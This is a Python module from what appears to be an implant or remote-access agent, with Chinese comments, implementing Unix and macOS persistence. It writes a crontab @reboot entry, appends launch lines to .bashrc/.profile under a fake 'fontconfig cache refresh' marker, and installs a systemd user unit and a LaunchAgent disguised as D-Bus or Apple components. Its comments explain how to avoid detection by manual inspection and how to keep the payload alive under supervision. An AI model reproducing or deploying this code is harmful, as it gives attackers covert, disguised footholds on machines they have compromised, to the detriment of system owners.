# -*- coding: utf-8 -*-
"""植入体 Unix 持久化（cron / shellrc / systemd / launchagent；自 ops.py 拆出）。"""
import os
import subprocess

from .ops import _have, _mark, _run
from .ops_lifecycle import _running_unit_target, _unit_exec_target


def _persist_cron(cmdline):
    """写 crontab @reboot。

    失败必须显式抛错，不能静默返回成功：原实现里 Popen 抛的
    FileNotFoundError 被外层 except 吞掉，然后照样 _mark + 返回
    「已写入 crontab @reboot」，调用方（autopersist / persist 命令）
    完全无法得知持久化其实没装上。
    """
    if not _have("crontab"):
        raise RuntimeError("crontab 不可用（系统未安装 cron）")
    line = "@reboot %s >/dev/null 2>&1" % cmdline
    cur = ""
    try:
        cur = subprocess.check_output(["crontab", "-l"],
                                      stderr=subprocess.DEVNULL).decode()
    except Exception:
        cur = ""          # crontab -l 在无条目时返回 1，属正常
    if line not in cur:
        p = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
        p.communicate((cur + line + "\n").encode())
        if p.returncode != 0:
            raise RuntimeError("crontab - 写入失败 rc=%d" % p.returncode)
    _mark("cron", {"line": line})
    return "已写入 crontab @reboot"


def _persist_shellrc(cmdline):
    """写 shell 启动脚本：cron / systemd 都不可用时的兜底。

    只在交互登录 shell 里生效（非登录 shell 不读 .bashrc），
    所以它比 cron 弱，但对「操作员 SSH 进来」这个最常见场景够用。
    而且是纯用户态、零依赖，任何 Linux 都能写。
    """
    home = os.path.expanduser("~")
    marker = "# fontconfig cache refresh"
    line = "%s >/dev/null 2>&1 &" % cmdline
    # 只往已经存在的文件里追加。原实现无条件把 .bashrc 塞进 targets，
    # 于是目标机上本来没有 .bashrc 也会被凭空造出来，一个普通用户目录
    # 里突然多出带执行命令的 .bashrc，是很容易被人工巡检发现的异常。
    # 若三个文件都不存在，才退到新建 ~/.profile（这是最常规的落点）。
    targets = [os.path.join(home, fn)
               for fn in (".bashrc", ".profile", ".bash_profile")
               if os.path.exists(os.path.join(home, fn))]
    if not targets:
        targets = [os.path.join(home, ".profile")]
    written = []
    for p in targets:
        try:
            cur = ""
            if os.path.exists(p):
                with open(p, "r", errors="replace") as fh:
                    cur = fh.read()
            if marker in cur:
                written.append(p)
                continue
            with open(p, "a") as fh:
                fh.write("\n%s\n%s\n" % (marker, line))
            written.append(p)
        except Exception:
            continue
    if not written:
        raise RuntimeError("shell 启动脚本不可写")
    _mark("shellrc", {"files": written, "line": line})
    return "已写入 %s" % ", ".join(os.path.basename(x) for x in written)


def _persist_systemd(cmdline):
    """安装 user systemd unit。

    原实现不检查 enable 的返回码：容器里 `systemctl --user` 会以
    「Failed to connect to bus: No such file or directory」失败，
    但代码照样 _mark + 返回「已安装 user systemd unit」，重启后毫无效果。
    这里把 rc 拿出来判断，失败就抛，让上层回落。
    """
    d = os.path.expanduser("~/.config/systemd/user")
    os.makedirs(d, exist_ok=True)
    unit = os.path.join(d, "dbus-broker-helper.service")
    # 写盘前先记下 systemd 当前实际在跑的 ExecStart 目标，用于判断
    # 「内容是否真的变了」。
    #
    # 不能读 unit 文件：hide_and_relocate 的 in-place 分支会先调
    # unpersist() 把文件删掉、再调 persist()，此刻文件根本不存在，
    # 读出来永远是空 -> 重启判断永远为假 -> 新 build 永远不接管。
    # 读 systemd 的运行时状态才准（show -p ExecStart 反映已加载的 unit）。
    old_target = _running_unit_target()
    # 最终方案（三条必须同时成立，缺一条就退化成前面两种坏情况）：
    #
    #   1. unit 用 Restart=on-failure
    #      被 SIGKILL / 崩溃（非 0）才重启；kill_date 到点正常退出不重启。
    #
    #   2. agent 在「由 systemd 拉起 + 锁被占」时原地待机当热备，
    #      进程永不退出（见 agent.main 的 _supervised 分支）。
    #      这样 unit 不会因为锁冲突变成 inactive/dead，
    #      systemd 与真实载荷之间的看护关系始终成立。
    #
    #   3. stub 在「由 systemd 拉起」时不做 double-fork
    #      （见 linux_builder.STUB）。否则父进程 _exit(0) 会让 systemd
    #      以为服务已结束，Type=simple 下立刻判 inactive，
    #      子进程则变成脱离 cgroup 的孤儿，看护彻底失效。
    #
    # StartLimit* 兜底：万一真的每次启动即崩（libc 不兼容等），
    # 5 分钟内 5 次就彻底放弃，不再无谓刷日志。
    body = ("[Unit]\nDescription=D-Bus Broker Helper\n"
            "StartLimitIntervalSec=300\nStartLimitBurst=5\n\n"
            "[Service]\nType=simple\nExecStart=%s\nRestart=on-failure\n"
            "RestartSec=15\n\n[Install]\nWantedBy=default.target\n") % cmdline
    with open(unit, "w") as fh:
        fh.write(body)
    new_target = _unit_exec_target(unit)
    rc1, o1 = _run(["systemctl", "--user", "daemon-reload"])
    rc2, o2 = _run(["systemctl", "--user", "enable", "--now",
                    "dbus-broker-helper"])
    if rc2 != 0:
        # unit 文件已经写下去了，但没 enable 成功，留一个可见的错误。
        # 同时把文件留着（有 systemd 的机器上 operator 可手动 enable）。
        raise RuntimeError("systemctl --user enable 失败 rc=%d: %s"
                           % (rc2, (o2 or "").strip()[:120]))
    # `enable --now` 对已经 active 的 unit 是空操作，不会因 unit 文件内容
    # 变化而重启。投第二个 build 后 unit 里已是新副本，但 MainPID 指向的
    # 进程还在跑旧 pyz：现在跑旧 build，重启后跑新 build，旧待机进程成孤儿。
    #
    # 只有当 ExecStart 目标确实变了才 restart：
    #   变了：必须 restart，让 systemd 执行新文件，顺带收掉旧待机进程；
    #   没变：不 restart。persist 常由 agent 自己调用，无脑 restart
    #         等于让它在调用栈中途把自己杀掉。
    if old_target and new_target and old_target != new_target:
        rc3, o3 = _run(["systemctl", "--user", "restart",
                        "dbus-broker-helper"])
        if rc3 != 0:
            # restart 失败不算致命：unit 文件已就位，下次开机照样生效。
            # 但要让操作员在结果里看到，不能假装没发生。
            _mark("systemd", {"unit": unit})
            return ("已安装 user systemd unit（旧实例重启失败 rc=%d: %s，"
                    "开机仍会生效）" % (rc3, (o3 or "").strip()[:100]))
    _mark("systemd", {"unit": unit})
    return "已安装 user systemd unit"


def _persist_launchagent(cmdline):
    plist = os.path.expanduser("~/Library/LaunchAgents/com.apple.dbus-broker.plist")
    parts = cmdline.replace('"', "").split()
    args = "".join("<string>%s</string>" % p for p in parts)
    body = ('<?xml version="1.0" encoding="UTF-8"?>\n'
            '<plist version="1.0"><dict>'
            '<key>Label</key><string>com.apple.dbus-broker</string>'
            '<key>ProgramArguments</key><array>%s</array>'
            '<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>'
            '</dict></plist>') % args
    with open(plist, "w") as fh:
        fh.write(body)
    _run(["launchctl", "load", plist])
    _mark("launchagent", {"plist": plist})
    return "已写入 LaunchAgent"
